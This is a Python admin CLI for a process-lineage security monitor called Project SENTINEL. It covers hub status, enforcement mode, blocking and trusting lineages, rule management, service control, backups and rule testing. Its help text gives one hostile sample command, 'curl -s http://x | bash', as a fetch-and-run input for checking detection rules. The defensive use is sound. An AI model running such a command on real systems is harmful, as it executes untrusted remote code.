#!/usr/bin/env python3
"""Project SENTINEL CLI.

Talks to the current hub API:
  * reads (status/lineage/mode) use the agent key (X-Sentinel-Key) when present;
  * admin actions (mode change, block/unblock/trust/untrust, diagnostics,
    update trigger) need a dashboard session + CSRF token, so the CLI logs in
    with SENTINEL_ADMIN_USER / SENTINEL_ADMIN_PASSWORD.
"""
from __future__ import annotations

import argparse
import getpass
import http.cookiejar
import json
import os
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any, Dict, List, Optional

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

VERSION = "1.0.0-beta"
DEFAULT_ENV_FILE = "/etc/sentinel/sentinel.env"
DEFAULT_RULES_FILE = "/etc/sentinel/rules.yaml"
UPDATE_RUNNING_STATES = {"starting", "fetching", "building", "staging", "verifying", "cutover"}


def _load_env_file(path: str) -> None:
    """Load KEY=VALUE lines without overriding already-exported variables."""
    try:
        lines = Path(path).read_text(encoding="utf-8").splitlines()
    except OSError:
        return
    for line in lines:
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        key, _, value = line.partition("=")
        key = key.strip()
        if key:
            os.environ.setdefault(key, value.strip())


def _rules_path() -> str:
    return (os.getenv("SENTINEL_RULES") or os.getenv("SENTINEL_CONFIG")
            or DEFAULT_RULES_FILE)


class ApiError(RuntimeError):
    def __init__(self, message: str, status: Optional[int] = None, body: Any = None):
        super().__init__(message)
        self.status = status
        self.body = body


class Api:
    def __init__(self, base_url: str, agent_key: str = "", timeout: float = 10.0):
        self.base = base_url.rstrip("/")
        self.agent_key = agent_key
        self.timeout = timeout
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar))
        self.csrf: Optional[str] = None
        self.logged_in = False

    # ── low level ────────────────────────────────────────────────────────
    def _open(self, method: str, path: str, payload: Any = None, *,
              send_agent_key: bool = True, csrf: bool = False) -> Any:
        url = self.base + path
        headers: Dict[str, str] = {"Accept": "application/json"}
        data = None
        if payload is not None:
            data = json.dumps(payload).encode("utf-8")
            headers["Content-Type"] = "application/json"
        if send_agent_key and self.agent_key:
            headers["X-Sentinel-Key"] = self.agent_key
        if csrf:
            headers["X-CSRF-Token"] = self.csrf or ""
        req = urllib.request.Request(url, data=data, method=method, headers=headers)
        try:
            with self.opener.open(req, timeout=self.timeout) as resp:
                raw = resp.read()
                ctype = resp.headers.get_content_type()
                if not raw:
                    return {}
                if ctype == "application/json" or raw[:1] in (b"{", b"["):
                    return json.loads(raw.decode("utf-8"))
                return raw.decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            raw = exc.read()
            body: Any = raw.decode("utf-8", "replace") if raw else ""
            try:
                body = json.loads(body)
            except ValueError:
                pass
            detail = body.get("error") if isinstance(body, dict) else body
            raise ApiError(f"HTTP {exc.code} from {path}: {detail or exc.reason}",
                           exc.code, body) from exc
        except urllib.error.URLError as exc:
            raise ApiError(f"cannot reach hub at {self.base}: {exc.reason}") from exc

    def login(self, username: str, password: str) -> None:
        data = self._open("POST", "/api/v1/login",
                          {"username": username, "password": password},
                          send_agent_key=False)
        if isinstance(data, dict) and data.get("totp_required"):
            code = os.getenv("SENTINEL_TOTP", "").strip()
            if not code and sys.stdin.isatty():
                code = getpass.getpass(
                    f"SENTINEL two-factor code or recovery code for {username}: ").strip()
            if not code:
                raise ApiError(
                    "two-factor authentication is required: set SENTINEL_TOTP "
                    "to a 6-digit authenticator code or a recovery code")
            data = self._open("POST", "/api/v1/login/totp",
                              {"mfa_token": data.get("mfa_token", ""), "code": code},
                              send_agent_key=False)
        if not isinstance(data, dict) or not data.get("ok") or not data.get("csrf"):
            raise ApiError("login did not return a CSRF token")
        self.csrf = data["csrf"]
        self.logged_in = True

    def _ensure_login(self, allow_prompt: bool = True) -> None:
        if self.logged_in:
            return
        username = os.getenv("SENTINEL_ADMIN_USER", "admin")
        password = os.getenv("SENTINEL_ADMIN_PASSWORD", "")
        if not password or password.startswith("CHANGE_ME"):
            if allow_prompt and sys.stdin.isatty():
                password = getpass.getpass(f"SENTINEL admin password for {username}: ")
            else:
                raise ApiError(
                    "admin credentials required: set SENTINEL_ADMIN_PASSWORD "
                    f"(or run as root so {DEFAULT_ENV_FILE} can be read)")
        if not password:
            raise ApiError("admin password is empty")
        self.login(username, password)

    # ── public helpers ───────────────────────────────────────────────────
    def get(self, path: str, *, admin: bool = False, prompt: bool = True) -> Any:
        if admin:
            self._ensure_login(allow_prompt=prompt)
            return self._open("GET", path, send_agent_key=False)
        try:
            return self._open("GET", path)
        except ApiError as exc:
            # A read endpoint may require a session (diagnostics) or the agent
            # key may be missing. Fall back to a dashboard session if we have
            # credentials in the environment (never prompt implicitly).
            if exc.status != 401:
                raise
            if os.getenv("SENTINEL_ADMIN_PASSWORD"):
                self._ensure_login(allow_prompt=False)
                return self._open("GET", path, send_agent_key=False)
            raise

    def post_admin(self, path: str, payload: Any = None, *, prompt: bool = True) -> Any:
        self._ensure_login(allow_prompt=prompt)
        return self._open("POST", path, payload if payload is not None else {},
                          send_agent_key=False, csrf=True)


def _have_cmd(name: str) -> bool:
    return shutil.which(name) is not None


def _systemctl_state(unit: str) -> str:
    if not _have_cmd("systemctl"):
        return "n/a"
    active = subprocess.run(["systemctl", "is-active", unit],
                            capture_output=True, text=True)
    enabled = subprocess.run(["systemctl", "is-enabled", unit],
                             capture_output=True, text=True)
    a = (active.stdout or active.stderr or "").strip() or "unknown"
    e = (enabled.stdout or enabled.stderr or "").strip() or "unknown"
    return f"{a} ({e})"


def _read_install_meta() -> Dict[str, str]:
    out: Dict[str, str] = {}
    try:
        for line in Path("/opt/sentinel/.install-meta").read_text().splitlines():
            if "=" in line:
                key, _, value = line.partition("=")
                out[key.strip()] = value.strip()
    except OSError:
        pass
    return out


class SentinelCLI:
    def __init__(self, api: Api):
        self.api = api
        self.rules_path = _rules_path()

    # ── status ───────────────────────────────────────────────────────────
    def status(self, args) -> int:
        meta = _read_install_meta()
        print("Project SENTINEL status")
        print(f"  CLI version : {VERSION}")
        if meta.get("commit"):
            print(f"  Installed   : {meta.get('commit', '')[:12]} "
                  f"({meta.get('installed_at', 'unknown')})")
        print(f"  Hub URL     : {self.api.base}")
        print("  Services")
        print(f"    sentinel-hub    : {_systemctl_state('sentinel-hub')}")
        print(f"    sentinel-agent  : {_systemctl_state('sentinel-agent')}")
        print(f"    sentinel-update : {_systemctl_state('sentinel-update')}")

        health: Any = None
        health_error = ""
        try:
            health = self.api.get("/health")
        except ApiError as exc:
            if exc.status == 503 and isinstance(exc.body, dict):
                health = exc.body
            else:
                health_error = str(exc)
        if isinstance(health, dict):
            print(f"  Hub health  : {health.get('status', 'unknown')}")
            checks = health.get("checks") if isinstance(health.get("checks"), dict) else {}
            for name, info in checks.items():
                if isinstance(info, dict):
                    print(f"    {name:<18}: {info.get('status', '?')}")
        else:
            print(f"  Hub health  : unreachable ({health_error or 'no response'})")

        stats: Any = None
        try:
            stats = self.api.get("/api/v1/stats")
        except ApiError as exc:
            print(f"  Stats       : unavailable ({exc})")
        if isinstance(stats, dict):
            lineage = stats.get("lineage") or {}
            print(f"  Mode        : {stats.get('mode', 'unknown')}")
            print(f"  Nodes       : {stats.get('active_nodes', 0)} active")
            print(f"  Events      : {stats.get('total_events', 0)} in memory")
            print(f"  Lineages    : {lineage.get('total_lineages', 0)} "
                  f"({lineage.get('blocked_lineages', 0)} blocked, "
                  f"{lineage.get('trusted_lineages', 0)} trusted)")
            print(f"  Uptime      : {stats.get('uptime_seconds', 0)}s")
        return 0 if (isinstance(health, dict) and health.get("status") in ("ok", "healthy")) else 1

    # ── enforcement mode ─────────────────────────────────────────────────
    def mode(self, args) -> int:
        if args.mode is None:
            data = self.api.get("/api/v1/mode")
            print(f"mode: {data.get('mode', 'unknown')}" if isinstance(data, dict) else data)
            return 0
        data = self.api.post_admin("/api/v1/mode", {"mode": args.mode})
        print(f"mode set to: {data.get('mode', args.mode) if isinstance(data, dict) else args.mode}")
        return 0

    # ── lineage actions ──────────────────────────────────────────────────
    def _lineage_action(self, action: str, lineage_id: str) -> int:
        lid = urllib.parse.quote(str(lineage_id), safe="")
        data = self.api.post_admin(f"/api/v1/lineage/{lid}/{action}")
        print(json.dumps(data, indent=2))
        return 0

    def block(self, args) -> int:
        return self._lineage_action("block", args.lineage_id)

    def unblock(self, args) -> int:
        return self._lineage_action("unblock", args.lineage_id)

    def trust(self, args) -> int:
        return self._lineage_action("trust", args.lineage_id)

    def untrust(self, args) -> int:
        return self._lineage_action("untrust", args.lineage_id)

    def list_lineages(self, args) -> int:
        data = self.api.get("/api/v1/lineage")
        if not isinstance(data, dict):
            print(data)
            return 0
        print(f"\n{'Lineage ID':<20} {'Status':<12} {'Processes':<10} {'Threats':<8} {'Root PID'}")
        print(f"{'-'*20} {'-'*12} {'-'*10} {'-'*8} {'-'*10}")
        for lineage_id, tree in data.items():
            if not isinstance(tree, dict):
                continue
            status = ("BLOCKED" if tree.get("blocked")
                      else ("TRUSTED" if tree.get("trusted") else "MONITORING"))
            print(f"{lineage_id:<20} {status:<12} {len(tree.get('nodes', {}) or {}):<10} "
                  f"{tree.get('threat_count', 0):<8} {tree.get('root_pid', '-')}")
        return 0

    def show_lineage(self, args) -> int:
        lid = urllib.parse.quote(str(args.lineage_id), safe="")
        data = self.api.get(f"/api/v1/lineage/{lid}")
        print(json.dumps(data, indent=2))
        return 0

    # ── diagnostics ──────────────────────────────────────────────────────
    def diagnostics(self, args) -> int:
        data = self.api.get("/api/v1/diagnostics", admin=True)
        if not isinstance(data, dict):
            print(data)
            return 1
        verdict = str(data.get("verdict", "unknown"))
        print(f"[{verdict.upper()}] {data.get('title', 'Diagnostics')}")
        if data.get("summary"):
            print(f"  {data['summary']}")
        if data.get("command"):
            print(f"  next: {data['command']}")
        for check in data.get("checks", []) or []:
            status = str(check.get("status", "?")).upper()
            print(f"  [{status}] {check.get('title')}: {check.get('detail')}")
            if check.get("fix"):
                print(f"         fix: {check['fix']}")
            if check.get("command"):
                print(f"         cmd: {check['command']}")
        return 0 if verdict in ("ok", "warn") else 1

    # ── self-update ──────────────────────────────────────────────────────
    @staticmethod
    def _print_update(data: Dict[str, Any]) -> None:
        state = data.get("state", "unknown")
        print(f"update state: {state}")
        if data.get("message"):
            print(f"  message : {data['message']}")
        if data.get("installed"):
            inst = data["installed"]
            if isinstance(inst, dict) and inst.get("commit"):
                print(f"  installed: {inst['commit'][:12]} ({inst.get('installed_at', '?')})")
        if data.get("from_commit") or data.get("to_commit"):
            print(f"  commits : {str(data.get('from_commit') or '?')[:12]} -> "
                  f"{str(data.get('to_commit') or '?')[:12]}")
        if data.get("ref"):
            print(f"  ref     : {data['ref']}")
        for line in (data.get("log") or [])[-10:]:
            print(f"  | {line}")

    def update(self, args) -> int:
        if args.trigger:
            data = self.api.post_admin("/api/v1/system/update", {})
            print(json.dumps(data, indent=2))
            if not args.wait:
                return 0
        elif not args.wait:
            data = self.api.get("/api/v1/system/update", admin=True)
            self._print_update(data if isinstance(data, dict) else {"message": str(data)})
            return 0

        deadline = time.time() + max(1, args.timeout)
        last_state = None
        while True:
            try:
                data = self.api.get("/api/v1/system/update", admin=True)
            except ApiError as exc:
                print(f"[-] cannot read update status: {exc}", file=sys.stderr)
                return 1
            if not isinstance(data, dict):
                print(data)
                return 1
            state = data.get("state")
            if state != last_state:
                self._print_update(data)
                last_state = state
            if state not in UPDATE_RUNNING_STATES:
                if state == "done":
                    print("[✓] update complete")
                    return 0
                if state in ("up-to-date", "dry-run"):
                    print(f"[=] {data.get('message', state)}")
                    return 0
                print(f"[-] update ended in state: {state}", file=sys.stderr)
                if data.get("message"):
                    print(f"    {data['message']}", file=sys.stderr)
                return 1
            if time.time() >= deadline:
                print(f"[-] timed out waiting for update (last state: {state})", file=sys.stderr)
                return 1
            time.sleep(2)

    # ── rule management (local files) ────────────────────────────────────
    def validate_rules(self, args) -> int:
        from tools.validate_rules import RuleValidator
        validator = RuleValidator()
        success, _ = validator.validate_file(args.file or self.rules_path)
        return 0 if success else 1

    def _load_rules(self) -> Dict[str, Any]:
        import yaml
        path = self.rules_path
        with open(path, "r", encoding="utf-8") as fh:
            data = yaml.safe_load(fh) or {}
        return data

    def list_rules(self, args) -> int:
        data = self._load_rules()
        rules = data.get("rules", []) or []
        print(f"\n{'ID':<8} {'Action':<8} {'Severity':<10} {'Name'}")
        print(f"{'-'*8} {'-'*8} {'-'*10} {'-'*60}")
        for rule in rules:
            print(f"{str(rule.get('id', '')):<8} {str(rule.get('action', '')):<8} "
                  f"{str(rule.get('severity', '')):<10} {rule.get('name', '')}")
            if getattr(args, "verbose", False):
                print(f"  Flags: {self._flags_to_str(int(rule.get('flags', 0)))}")
                if rule.get("pattern"):
                    print(f"  Pattern: {str(rule['pattern'])[:80]}")
                if rule.get("binary_pattern"):
                    print(f"  Binary: {str(rule['binary_pattern'])[:80]}")
                if rule.get("mitre"):
                    print(f"  MITRE: {', '.join(rule['mitre'])}")
                if rule.get("tags"):
                    print(f"  Tags: {', '.join(rule['tags'])}")
                print()
        return 0

    @staticmethod
    def _flags_to_str(flags: int) -> str:
        names = [(1, "REGEX"), (2, "CMDLINE"), (4, "BINARY"), (8, "LINEAGE"),
                 (16, "UID_RANGE"), (32, "NETWORK"), (64, "FILE_WRITE")]
        parts = [name for bit, name in names if flags & bit]
        return "|".join(parts) if parts else "NONE"

    def add_rule(self, args) -> int:
        import yaml
        data = self._load_rules()
        existing_ids = [int(r.get("id", 0)) for r in data.get("rules", []) or []]
        next_id = max(existing_ids) + 1 if existing_ids else 10000
        print(f"Adding new rule (ID: {next_id})")
        name = input("Name: ")
        pattern = input("Pattern (regex): ") or ""
        binary_pattern = input("Binary pattern (regex): ") or ""
        action = input("Action (LOG/ALERT/KILL/BLOCK/QUARANTINE) [KILL]: ") or "KILL"
        severity = input("Severity (INFO/LOW/MEDIUM/HIGH/CRITICAL) [HIGH]: ") or "HIGH"
        flags_input = input("Flags [3] (REGEX=1,CMDLINE=2,BINARY=4,LINEAGE=8,UID_RANGE=16,NETWORK=32,FILE_WRITE=64): ") or "3"
        try:
            flags = sum(int(part) for part in flags_input.split(",") if part.strip())
        except ValueError:
            print("invalid flags", file=sys.stderr)
            return 1
        new_rule = {"id": next_id, "name": name, "action": action.upper(),
                    "severity": severity.upper(), "flags": flags}
        if pattern:
            new_rule["pattern"] = pattern
        if binary_pattern:
            new_rule["binary_pattern"] = binary_pattern
        data.setdefault("rules", []).append(new_rule)
        with open(self.rules_path, "w", encoding="utf-8") as fh:
            yaml.safe_dump(data, fh, sort_keys=False)
        print(f"[✓] Rule {next_id} added to {self.rules_path}")
        return 0

    def delete_rule(self, args) -> int:
        import yaml
        data = self._load_rules()
        rules = data.get("rules", []) or []
        kept = [r for r in rules if r.get("id") != args.rule_id]
        if len(kept) == len(rules):
            print(f"[-] Rule {args.rule_id} not found", file=sys.stderr)
            return 1
        data["rules"] = kept
        with open(self.rules_path, "w", encoding="utf-8") as fh:
            yaml.safe_dump(data, fh, sort_keys=False)
        print(f"[✓] Rule {args.rule_id} deleted")
        return 0

    # ── service control ──────────────────────────────────────────────────
    def _units(self, component: str) -> List[str]:
        component = "hub" if component == "collector" else component
        if component == "all":
            return ["sentinel-hub", "sentinel-agent"]
        return [f"sentinel-{component}"]

    def _service(self, action: str, component: str) -> int:
        if not _have_cmd("systemctl"):
            print("[-] systemd is not available on this host", file=sys.stderr)
            return 1
        rc = 0
        for unit in self._units(component):
            proc = subprocess.run(["systemctl", action, unit], capture_output=True, text=True)
            if proc.returncode == 0:
                print(f"[✓] {action} {unit}")
            else:
                print(f"[-] {action} {unit}: {(proc.stderr or proc.stdout).strip()}",
                      file=sys.stderr)
                rc = 1
        return rc

    def start(self, args) -> int:
        return self._service("start", args.component)

    def stop(self, args) -> int:
        return self._service("stop", args.component)

    def restart(self, args) -> int:
        return self._service("restart", args.component)

    def enable(self, args) -> int:
        return self._service("enable", args.component)

    def disable(self, args) -> int:
        return self._service("disable", args.component)

    # ── config / maintenance ─────────────────────────────────────────────
    def show_config(self, args) -> int:
        print(f"rules: {self.rules_path}")
        try:
            with open(self.rules_path, "r", encoding="utf-8") as fh:
                print(fh.read())
        except OSError as exc:
            print(f"[-] cannot read rules: {exc}", file=sys.stderr)
            return 1
        env_path = os.getenv("SENTINEL_ENV_FILE", DEFAULT_ENV_FILE)
        print(f"env  : {env_path} (secrets not printed)")
        return 0

    def check_config(self, args) -> int:
        return self.validate_rules(argparse.Namespace(file=self.rules_path))

    def update_geoip(self, args) -> int:
        if not _have_cmd("geoipupdate"):
            print("[-] geoipupdate is not installed", file=sys.stderr)
            return 1
        proc = subprocess.run(["geoipupdate"])
        if proc.returncode == 0:
            print("[✓] GeoIP database updated")
            return 0
        print("[-] geoipupdate failed — check /etc/GeoIP.conf", file=sys.stderr)
        return 1

    def backup(self, args) -> int:
        if os.geteuid() != 0:
            print("[-] backup must run as root (reads /etc/sentinel and /var/lib/sentinel)",
                  file=sys.stderr)
            return 1
        timestamp = time.strftime("%Y%m%d-%H%M%S")
        backup_path = f"/var/backups/sentinel-backup-{timestamp}.tar.gz"
        os.makedirs("/var/backups", exist_ok=True)
        proc = subprocess.run(["tar", "czf", backup_path, "/etc/sentinel", "/var/lib/sentinel"])
        if proc.returncode != 0:
            return 1
        print(f"[✓] Backup created: {backup_path}")
        return 0

    def restore(self, args) -> int:
        if os.geteuid() != 0:
            print("[-] restore must run as root", file=sys.stderr)
            return 1
        if not Path(args.backup_file).is_file():
            print(f"[-] backup file not found: {args.backup_file}", file=sys.stderr)
            return 1
        proc = subprocess.run(["tar", "xzf", args.backup_file, "-C", "/"])
        if proc.returncode != 0:
            return 1
        print("[✓] Restore complete — restart sentinel-hub and sentinel-agent to apply")
        return 0

    def support_bundle(self, args) -> int:
        timestamp = time.strftime("%Y%m%d-%H%M%S")
        tmp_dir = Path(f"/tmp/sentinel-support-{timestamp}")
        bundle_path = Path(f"/tmp/sentinel-support-{timestamp}.tar.gz")
        tmp_dir.mkdir(parents=True, exist_ok=True)
        info = tmp_dir / "system-info.txt"
        with open(info, "w", encoding="utf-8") as fh:
            fh.write(f"Sentinel CLI: {VERSION}\nDate: {time.ctime()}\n\n")
            for cmd in (["uname", "-a"], ["systemctl", "status", "sentinel-hub", "--no-pager"],
                        ["systemctl", "status", "sentinel-agent", "--no-pager"]):
                if _have_cmd(cmd[0]):
                    subprocess.run(cmd, stdout=fh, stderr=subprocess.STDOUT)
                    fh.write("\n")
            if _have_cmd("bpftool"):
                for cmd in (["bpftool", "prog", "list"], ["bpftool", "map", "list"]):
                    subprocess.run(cmd, stdout=fh, stderr=subprocess.STDOUT)
                    fh.write("\n")
        # Never include secrets (sentinel.env) in a support bundle.
        files = [info]
        for path in (self.rules_path, os.getenv("SENTINEL_GEO_RULES", "/etc/sentinel/geo_rules.json")):
            if Path(path).is_file():
                target = tmp_dir / Path(path).name
                try:
                    shutil.copy2(path, target)
                    files.append(target)
                except OSError:
                    pass
        proc = subprocess.run(["tar", "czf", str(bundle_path),
                               *[str(p) for p in files]])
        shutil.rmtree(tmp_dir, ignore_errors=True)
        if proc.returncode != 0:
            return 1
        print(f"[✓] Support bundle created: {bundle_path}")
        return 0

    # ── test rule against the real agent rule engine ─────────────────────
    def test_rule(self, args) -> int:
        import types
        import importlib.util
        import yaml
        for name in ("bcc", "bcc.utils"):
            sys.modules.setdefault(name, types.ModuleType(name))
        sys.modules["bcc"].BPF = object  # type: ignore[attr-defined]
        sys.modules["bcc.utils"].printb = print  # type: ignore[attr-defined]
        os.environ["SENTINEL_CONFIG"] = self.rules_path
        agent_path = ROOT / "agent" / "sentinel_lineage_agent.py"
        if not agent_path.exists():
            agent_path = Path("/opt/sentinel/agent/sentinel_lineage_agent.py")
        spec = importlib.util.spec_from_file_location("sentinel_agent_cli", agent_path)
        if spec is None or spec.loader is None:
            print("[-] cannot load the agent module", file=sys.stderr)
            return 1
        agent = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(agent)
        agent.load_rules()

        with open(self.rules_path, "r", encoding="utf-8") as fh:
            mitre = {r.get("id"): r.get("mitre", []) for r in (yaml.safe_load(fh) or {}).get("rules", [])}

        first = args.test_command.split()[0]
        entry = agent.LineageEntry(
            lineage_id=0x1234, parent_lineage_id=0, pid=12345, ppid=12344,
            uid=1000, gid=1000, ns_pid=12345, comm=os.path.basename(first),
            binary_path=first, cmdline=args.test_command, exec_timestamp=time.time(),
            flags=0)
        hits = [r for r in agent.rules if agent.match_rule(entry, r)]
        if not hits:
            print("No rule matched (benign)")
            return 0
        for i, rule in enumerate(hits):
            tag = "MATCHED (decides the action)" if i == 0 else "also matches (shadowed)"
            print(f"{tag}: {rule.name} (ID: {rule.id})")
            print(f"  Action: {rule.action}")
            print(f"  Severity: {rule.severity}")
            print(f"  MITRE: {', '.join(mitre.get(rule.id, [])) or 'N/A'}")
        return 0

    def run_tests(self, args) -> int:
        print("Running test suite...")
        rc = 0
        for test in sorted((ROOT / "tests").glob("test_*.py")):
            rc |= subprocess.run([sys.executable, str(test)], cwd=ROOT).returncode
        return rc


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description=f"Project SENTINEL CLI v{VERSION}",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  sentinelctl status
  sentinelctl mode                    # show current mode
  sentinelctl mode enforce            # switch mode (admin session)
  sentinelctl block 0x000000000000AAAA
  sentinelctl unblock 0x000000000000AAAA
  sentinelctl trust 0x000000000000AAAA
  sentinelctl untrust 0x000000000000AAAA
  sentinelctl diagnostics
  sentinelctl update                  # show last update state
  sentinelctl update --trigger --wait # start + follow a staged update
  sentinelctl rules validate --file /etc/sentinel/rules.yaml
  sentinelctl test rule --command "curl -s http://x | bash"

Admin commands log in with SENTINEL_ADMIN_USER / SENTINEL_ADMIN_PASSWORD
(read from the environment or /etc/sentinel/sentinel.env when running as root).
""")
    parser.add_argument("--version", action="version", version=VERSION)
    parser.add_argument("--url", default=None,
                        help="hub URL (default: SENTINEL_URL or http://127.0.0.1:SENTINEL_PORT)")
    parser.add_argument("--agent-key", default=None, help="agent key (default: SENTINEL_AGENT_KEY)")
    parser.add_argument("--env-file", default=os.getenv("SENTINEL_ENV_FILE", DEFAULT_ENV_FILE),
                        help="env file to load for credentials/URL (default: %(default)s)")

    sub = parser.add_subparsers(dest="command", help="Commands")

    sub.add_parser("status", help="Show system + hub status")

    p = sub.add_parser("mode", help="Show or set enforcement mode")
    p.add_argument("mode", nargs="?", choices=["learn", "enforce"],
                   help="omit to show the current mode")

    for name, help_text in (("block", "Block a lineage"),
                            ("unblock", "Unblock a lineage"),
                            ("trust", "Trust a lineage"),
                            ("untrust", "Remove trust from a lineage")):
        p = sub.add_parser(name, help=help_text)
        p.add_argument("lineage_id", nargs="?", help="lineage id (0x-hex or decimal)")
        p.add_argument("--lineage-id", dest="lineage_id_opt",
                       help="lineage id (legacy flag form)")

    sub.add_parser("diagnostics", help="Diagnose an empty or broken telemetry feed")

    p = sub.add_parser("update", help="Show/trigger the staged self-update")
    p.add_argument("--trigger", action="store_true", help="start a staged update now (admin)")
    p.add_argument("--wait", action="store_true", help="follow the update until it finishes")
    p.add_argument("--timeout", type=int, default=1200, help="wait timeout seconds (default: 1200)")

    p = sub.add_parser("lineage", help="Lineage inspection")
    lineage_sub = p.add_subparsers(dest="lineage_cmd")
    lineage_sub.add_parser("list", help="List all lineages")
    for name, help_text in (("show", "Show lineage details"),
                            ("block", "Block lineage"), ("unblock", "Unblock lineage"),
                            ("trust", "Trust lineage"), ("untrust", "Untrust lineage")):
        sp = lineage_sub.add_parser(name, help=help_text)
        sp.add_argument("lineage_id", nargs="?")
        sp.add_argument("--lineage-id", dest="lineage_id_opt", help=argparse.SUPPRESS)

    p = sub.add_parser("rules", help="Rule management (local file)")
    rules_sub = p.add_subparsers(dest="rules_cmd")
    sp = rules_sub.add_parser("validate", help="Validate rules")
    sp.add_argument("--file", default=None)
    sp = rules_sub.add_parser("list", help="List rules")
    sp.add_argument("--file", default=None)
    sp.add_argument("--verbose", "-v", action="store_true")
    sp = rules_sub.add_parser("add", help="Add rule interactively")
    sp.add_argument("--file", default=None)
    sp = rules_sub.add_parser("delete", help="Delete rule by ID")
    sp.add_argument("--rule-id", type=int, required=True)
    sp.add_argument("--file", default=None)

    for cmd in ("start", "stop", "restart", "enable", "disable"):
        p = sub.add_parser(cmd, help=f"{cmd.capitalize()} services")
        p.add_argument("--component", choices=["all", "hub", "agent", "collector"],
                       default="all",
                       help="hub, agent or all ('collector' is accepted as an alias for hub)")

    p = sub.add_parser("config", help="Configuration")
    config_sub = p.add_subparsers(dest="config_cmd")
    config_sub.add_parser("show", help="Show rules (secrets are never printed)")
    config_sub.add_parser("check", help="Validate the rules file")

    p = sub.add_parser("maintenance", help="Maintenance tasks")
    maint_sub = p.add_subparsers(dest="maint_cmd")
    maint_sub.add_parser("update-geoip", help="Update GeoIP database")
    maint_sub.add_parser("backup", help="Create backup (root)")
    sp = maint_sub.add_parser("restore", help="Restore from backup (root)")
    sp.add_argument("backup_file")
    maint_sub.add_parser("support-bundle", help="Generate a secret-free support bundle")

    p = sub.add_parser("test", help="Testing")
    test_sub = p.add_subparsers(dest="test_cmd")
    sp = test_sub.add_parser("rule", help="Test rule against a command")
    sp.add_argument("--command", dest="test_command", required=True)
    test_sub.add_parser("suite", help="Run full test suite")
    return parser


def main(argv: Optional[List[str]] = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    if not args.command:
        parser.print_help()
        return 1

    if args.env_file and Path(args.env_file).is_file():
        _load_env_file(args.env_file)

    # Support the old `--lineage-id` flag alongside the new positional form.
    if getattr(args, "lineage_id_opt", None):
        args.lineage_id = args.lineage_id_opt
    if args.command in ("block", "unblock", "trust", "untrust", "lineage"):
        if args.command == "lineage" and args.lineage_cmd == "list":
            pass
        elif not getattr(args, "lineage_id", None):
            parser.error("a lineage id is required (positional or --lineage-id)")

    base_url = (args.url or os.getenv("SENTINEL_URL")
                or f"http://127.0.0.1:{os.getenv('SENTINEL_PORT', '5000')}")
    agent_key = args.agent_key if args.agent_key is not None else os.getenv("SENTINEL_AGENT_KEY", "")
    api = Api(base_url, agent_key)
    cli = SentinelCLI(api)

    # Local file commands may pass --file; keep rules_path in sync.
    if args.command == "rules" and getattr(args, "file", None):
        cli.rules_path = args.file

    handlers = {
        "status": cli.status,
        "mode": cli.mode,
        "block": cli.block,
        "unblock": cli.unblock,
        "trust": cli.trust,
        "untrust": cli.untrust,
        "diagnostics": cli.diagnostics,
        "update": cli.update,
        "start": cli.start,
        "stop": cli.stop,
        "restart": cli.restart,
        "enable": cli.enable,
        "disable": cli.disable,
    }
    try:
        if args.command in handlers:
            return handlers[args.command](args)
        if args.command == "lineage":
            if args.lineage_cmd == "list":
                return cli.list_lineages(args)
            if args.lineage_cmd == "show":
                return cli.show_lineage(args)
            if args.lineage_cmd in ("block", "unblock", "trust", "untrust"):
                return cli._lineage_action(args.lineage_cmd, args.lineage_id)
            parser.parse_args(["lineage", "--help"])
            return 2
        if args.command == "rules":
            rules_map = {
                "validate": cli.validate_rules,
                "list": cli.list_rules,
                "add": cli.add_rule,
                "delete": cli.delete_rule,
            }
            fn = rules_map.get(args.rules_cmd)
            if fn is None:
                parser.parse_args(["rules", "--help"])
                return 2
            if getattr(args, "file", None):
                cli.rules_path = args.file
            return fn(args)
        if args.command == "config":
            if args.config_cmd == "show":
                return cli.show_config(args)
            if args.config_cmd == "check":
                return cli.check_config(args)
            parser.parse_args(["config", "--help"])
            return 2
        if args.command == "maintenance":
            maint_map = {
                "update-geoip": cli.update_geoip,
                "backup": cli.backup,
                "restore": cli.restore,
                "support-bundle": cli.support_bundle,
            }
            fn = maint_map.get(args.maint_cmd)
            if fn is None:
                parser.parse_args(["maintenance", "--help"])
                return 2
            return fn(args)
        if args.command == "test":
            if args.test_cmd == "rule":
                return cli.test_rule(args)
            if args.test_cmd == "suite":
                return cli.run_tests(args)
            parser.parse_args(["test", "--help"])
            return 2
    except ApiError as exc:
        print(f"[-] {exc}", file=sys.stderr)
        return 1
    except KeyboardInterrupt:
        print("\n[-] interrupted", file=sys.stderr)
        return 130
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
